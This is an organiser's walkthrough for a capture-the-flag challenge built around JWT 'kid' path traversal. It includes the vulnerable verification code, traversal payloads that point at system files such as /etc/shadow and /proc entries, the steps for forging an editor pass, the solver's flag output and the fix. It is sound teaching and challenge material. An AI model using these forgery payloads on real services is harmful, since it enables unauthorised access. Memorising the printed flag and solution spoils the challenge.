# astaga berKIDding — walkthrough

**Spoilers.** Organiser-facing. The page players see is `README.md`; the text for
the platform description is `docs/BRIEF.md`.

```mermaid
graph LR
    A["POST /login<br/>just a name"] --> B["reader pass<br/>kid=reader.key"]
    B --> C["GET /admin<br/>403"]
    C --> D["debug panel:<br/>kid + reason"]
    D --> E["name a file with<br/>predictable contents"]
    E --> F["sign an editor pass<br/>with the key 'Linux\n'"]
    F --> G["GET /admin -> flag"]
```

## The core, in one paragraph

This is not a challenge about reading a key file. Nothing in the application ever
returns the contents of a file, and the exploit never needs them. `kid` is
attacker-controlled and is joined onto the key directory, so the only thing an
attacker has to do is **name a file whose contents are fixed and public**.
`/proc/sys/kernel/ostype` holds `Linux\n`; the server then verifies the pass using
those six bytes as the HMAC secret, which the attacker already knows. With a
secret in hand, a pass claiming `role: editor` can be signed and the Editor's
Desk opens.

## The site

A small internal journal. The front page is public and only carries summaries;
the notes themselves need a pass.

| Route | Access | Notes |
| --- | --- | --- |
| `/` | public | front page, list of published notes |
| `/login` | public | "Get a reader pass" — **a name, nothing else**, no password |
| `/article/<slug>` | reader or editor pass | the note itself |
| `/admin` | **editor** pass | the Editor's Desk, and where the flag is |
| `/healthz` | public | service metadata, leaks `keys_dir` |

No page decodes a pass for the reader, and the three articles are ordinary
internal write-ups about an office plant, a standup time, and an offsite — they
hint at nothing. The header and payload have to be pulled apart by hand.

## The defect

`app/app.py`, in `verify_token`:

```python
kid = header.get("kid", "reader.key")
key_path = KEYS_DIR + "/" + kid          # KEYS_DIR = "/apps/keys"
if not os.path.isfile(key_path):
    raise TokenError(f"Key file not found: {key_path}")
with open(key_path, "rb") as handle:
    key = handle.read()
if not key:
    raise TokenError("Empty key")
if alg not in ALLOWED_ALGORITHMS:
    raise TokenError(f"Algorithm not allowed: {alg}")
return jwt.decode(token, key, algorithms=[alg])
```

`kid` comes from an unverified pass and is joined straight onto a path, with no
normalisation and no containment check. Looking up a signing key therefore
becomes "read any regular, readable file" — and a file whose contents can be
predicted is as good as a file you can read.

The guards above are real and they work. None of them touches the bug.

## The way in: the debug panel on the Editor's Desk

`/admin` deliberately does not just refuse. Its rejection page reports the kid
the pass asked for and what the verifier made of it:

```
403 — Access denied
Your pass is valid as reader. The Editor's Desk is for editor passes only --
unpublished proofs stay locked.

Debug
  kid        reader.key
  algorithm  HS256
  result     pass is valid as 'reader', but the Editor's Desk requires 'editor'
```

That is what hands the player their first facts without leaking any source: the
header is called `kid`, and the verifier looks up a per-role key file. The same
panel answers every dead end with a specific message.

`solver/tester.py` sends one probe per payload and prints the whole table, so the
guards can be read from the outside:

```
python3 solver/tester.py
```

| `kid` | the panel says |
| --- | --- |
| absent | falls back to `reader.key` |
| `null` | `kid cannot be null` |
| `""` or whitespace | `kid cannot be empty` |
| a number or a list | `kid must be a string, got int` |
| `' OR 1=1--` | `Key file not found: /apps/keys/' OR 1=1--` |
| `../../../dev/null` | `Key file not found: /apps/keys/../../../dev/null` |
| `../../etc/environment` | `Empty key` |
| `alg: none` | `Algorithm not allowed: none` |

The not-found message echoes the path, which is the intended way to learn where
keys live and how `kid` is used to find one.

## The chain

1. `POST /login` with any name → a reader pass, `kid` = `reader.key`.
2. `GET /admin` → `403`, and the panel names the `kid` and the reason.
3. Take the pass apart (base64 on the first two segments): header
   `{"alg":"HS256","kid":"reader.key","typ":"JWT"}`, payload carries `role`.
4. Flip `role` to `editor`, and change `kid` to a file whose contents you can
   predict: `../../proc/sys/kernel/ostype`, which holds `Linux\n`. Sign with
   those exact bytes as the HMAC key.
5. `GET /admin` with that pass → `200` and the flag.

`KEYS_DIR` is two levels below the filesystem root (`/apps/keys`), so `../../`
is enough. Candidates, most reliable first:

| `kid` | file contents |
| --- | --- |
| `../../proc/sys/kernel/ostype` | `Linux\n` |
| `../../proc/sys/kernel/randomize_va_space` | `2\n` |
| `../../etc/hostname` | `keyring-prod-01\n` (pinned by `compose.yaml`) |
| `../../proc/self/cmdline` | the gunicorn argv, also fixed |

## Dead ends, and why (all asserted in `solver/exploit.py`)

| Attempt | Result |
| --- | --- |
| `kid` absent | not a dead end: it falls back to `reader.key` |
| `kid: null` | `401 kid cannot be null` |
| `kid: ""` | `401 kid cannot be empty` |
| `kid: 7` | `401 kid must be a string, got int` |
| `kid: ../../../dev/null` | character device, `os.path.isfile` `False` → `401 Key file not found` |
| `kid: ../../dev/zero` | not a regular file → `401`, immediately (otherwise: unbounded read) |
| `kid: ../../proc/self/fd/1` | not a regular file → `401`, immediately (otherwise: blocks forever) |
| `kid: ../../etc/environment` | a real, zero-byte regular file → `401 Empty key` |
| `kid: ../../etc/shadow` | exists but is not readable by the app user → `401 Permission denied` |
| `alg: none` | not in the whitelist → `401 Algorithm not allowed: none` |
| `kid: editor.key` | valid path, unknown secret → `401 Signature verification failed` |

The empty-key rule stays reachable without a planted file: the base image ships
empty regular files such as `/etc/environment` and `/etc/subuid`.

What matters: the application user (`appuser`, uid 1001) can only read key files
owned by its group. `editor.key` sits on disk and can be named, but its contents
never leak through any response — and the exploit never needs them.

## Why the flag in the environment does not sink this

Passes are issued with the flag read from `GZCTF_FLAG`, and Docker leaves the
container environment in PID 1's memory block — readable at `/proc/1/environ`.

In Tembok Api that was fatal, because that challenge has a *file sink* that
returns the contents of any file to the attacker. This one does not, and that is
the whole point of the design: `kid` selects a key, it does not return a file.
The only observable is whether the signature verifies — a one-bit oracle — and
PyJWT compares with `hmac.compare_digest`, so there is no timing leak either. To
use `/proc/1/environ` as a key, an attacker must already know its exact contents,
flag included.

That is asserted in `solver/exploit.py`, and `docs/DEPLOY.md` records the
condition that keeps the argument true: never add an endpoint that returns file
contents.

## The denial-of-service guard

The same line that makes the challenge solvable also makes it dangerous if left
alone: reading a device that never ends grows the buffer without bound, and
reading a pipe blocks forever. The existing `os.path.isfile` closes both, because
only regular files get through. The `mem_limit` / `pids_limit` / `cpus` limits in
`compose.yaml` are the second net.

## Running the solver

```bash
docker compose up -d --build
python3 solver/solve.py                 # reference solver
python3 solver/tester.py                # what the debug panel says for each kid
python3 solver/tokens.py                # ready-made passes to paste by hand
python3 solver/exploit.py               # same chain + 17 assertions
./solver/verify.sh                      # end-to-end: build, boot, solve, assert
```

Expected solver output:

```
[*] target: http://localhost:5000
[1] POST /login -> pass role=reader kid=reader.key
[2] GET /admin as reader -> 403 (kid='reader.key', pass is valid as 'reader', but the Editor's Desk requires 'editor')
[3] kid='../../proc/sys/kernel/ostype' key='Linux\n' -> 200
[+] FLAG: HackToday26{k1d_p4th_tr4v3rs4l_2_kn0wn_f1l3_k3y_f0rg3ry}
```

## The fix

Any one of these is enough:

1. Validate `kid`: accept only a known set of names, reject `/`, `\` and `..`,
   then check containment after resolution.

   ```python
   root = os.path.realpath(KEYS_DIR)
   key_path = os.path.realpath(os.path.join(root, kid))
   if key_path != root and not key_path.startswith(root + os.sep):
       raise TokenError("Invalid kid")
   ```

2. Do not take the algorithm from the pass; pin it server-side per key.
3. Use asymmetric keys (RS256/ES256) so a readable public file can never be
   abused as an HMAC secret, and look keys up through a fixed name map rather
   than through the filesystem.

Note that fix 1 is what this challenge is really about: the bug is that `kid` is
a *path*, not a *name*. Everything else — the verbose panel, the empty-key rule,
the algorithm whitelist — is scaffolding around that one line.

## Provenance

The bug class is the long-known *JWT `kid` path traversal / key confusion*. What
is rewritten here is the target: an internal journal with tiered passes,
per-role key files on disk, and guards that were made genuinely correct so that
`alg: none` and `/dev/null` are closed and the player has to reach a file whose
contents can be predicted.
